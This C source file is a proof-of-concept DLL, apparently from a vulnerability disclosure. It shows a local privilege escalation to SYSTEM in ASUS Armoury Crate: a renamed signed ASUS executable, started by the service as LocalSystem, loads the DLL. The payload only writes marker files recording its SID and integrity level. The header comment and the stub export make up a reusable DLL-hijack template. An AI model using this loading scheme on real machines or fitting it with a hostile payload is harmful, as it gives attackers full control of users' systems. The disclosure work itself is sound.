/* BENIGN PROOF PAYLOAD - ASUS Armoury Crate FestsEffect std -> SYSTEM.
 *
 * Loaded as CommonPlugin.dll by a renamed copy of a genuine ASUS-signed EXE
 * (FestivalExecutionProvider\CustomShape.exe), which the ArmouryCrate service starts as LocalSystem.
 * On DLL_PROCESS_ATTACH it records its own token user SID, integrity level, host image and PID to two files:
 *   C:\Windows\System32\asus_ac_festseffect_poc_SYSTEM.txt  - a standard user cannot write here: proof of SYSTEM
 *   C:\ProgramData\ASUS\asus_ac_festseffect_poc.txt         - same text, readable by the user who ran the PoC
 * Nothing else: no persistence, no network, no registry, no process creation, no privilege use.
 */
#include <windows.h>
#include <sddl.h>

#define MARK_SYSTEM "C:\\Windows\\System32\\asus_ac_festseffect_poc_SYSTEM.txt"
#define MARK_USER   "C:\\ProgramData\\ASUS\\asus_ac_festseffect_poc.txt"

static void token_info(char *sid, int cbs, char *il, int cbi)
{
    HANDLE tok = NULL; lstrcpynA(sid, "UNKNOWN", cbs); lstrcpynA(il, "UNKNOWN", cbi);
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return;
    DWORD len = 0; GetTokenInformation(tok, TokenUser, NULL, 0, &len);
    if (len) { TOKEN_USER *tu = (TOKEN_USER *)LocalAlloc(LPTR, len);
        if (tu && GetTokenInformation(tok, TokenUser, tu, len, &len)) { LPSTR s = NULL; if (ConvertSidToStringSidA(tu->User.Sid, &s)) { lstrcpynA(sid, s, cbs); LocalFree(s); } }
        if (tu) LocalFree(tu); }
    len = 0; GetTokenInformation(tok, TokenIntegrityLevel, NULL, 0, &len);
    if (len) { TOKEN_MANDATORY_LABEL *ml = (TOKEN_MANDATORY_LABEL *)LocalAlloc(LPTR, len);
        if (ml && GetTokenInformation(tok, TokenIntegrityLevel, ml, len, &len)) { LPSTR s = NULL; if (ConvertSidToStringSidA(ml->Label.Sid, &s)) { lstrcpynA(il, s, cbi); LocalFree(s); } }
        if (ml) LocalFree(ml); }
    CloseHandle(tok);
}

static void write_marker(void)
{
    char sid[256], il[64], host[MAX_PATH] = "?";
    token_info(sid, sizeof(sid), il, sizeof(il));
    GetModuleFileNameA(NULL, host, MAX_PATH);
    SYSTEMTIME st; GetSystemTime(&st);
    char buf[1600];
    wsprintfA(buf,
        "ASUS Armoury Crate FestsEffect PoC - benign proof payload\r\n"
        "utc=%04d-%02d-%02d %02d:%02d:%02d\r\n"
        "token_user_sid=%s%s\r\n"
        "integrity_level=%s%s\r\n"
        "host_exe=%s\r\n"
        "pid=%lu\r\n"
        "----\r\n",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond,
        sid, lstrcmpA(sid, "S-1-5-18") == 0 ? "  (NT AUTHORITY\\SYSTEM)" : "",
        il,  lstrcmpA(il, "S-1-16-16384") == 0 ? "  (System)" : "",
        host, GetCurrentProcessId());
    const char *paths[2] = { MARK_SYSTEM, MARK_USER };
    for (int i = 0; i < 2; i++) {
        HANDLE h = CreateFileA(paths[i], FILE_APPEND_DATA, FILE_SHARE_READ, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h != INVALID_HANDLE_VALUE) { DWORD w = 0; WriteFile(h, buf, lstrlenA(buf), &w, NULL); CloseHandle(h); }
    }
}

/* One stub aliased by every export in CommonPlugin.def, so the host EXE's import snap succeeds. */
__declspec(dllexport) void stub(void) { }

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r)
{
    (void)h; (void)r;
    if (reason == DLL_PROCESS_ATTACH) write_marker();
    return TRUE;
}
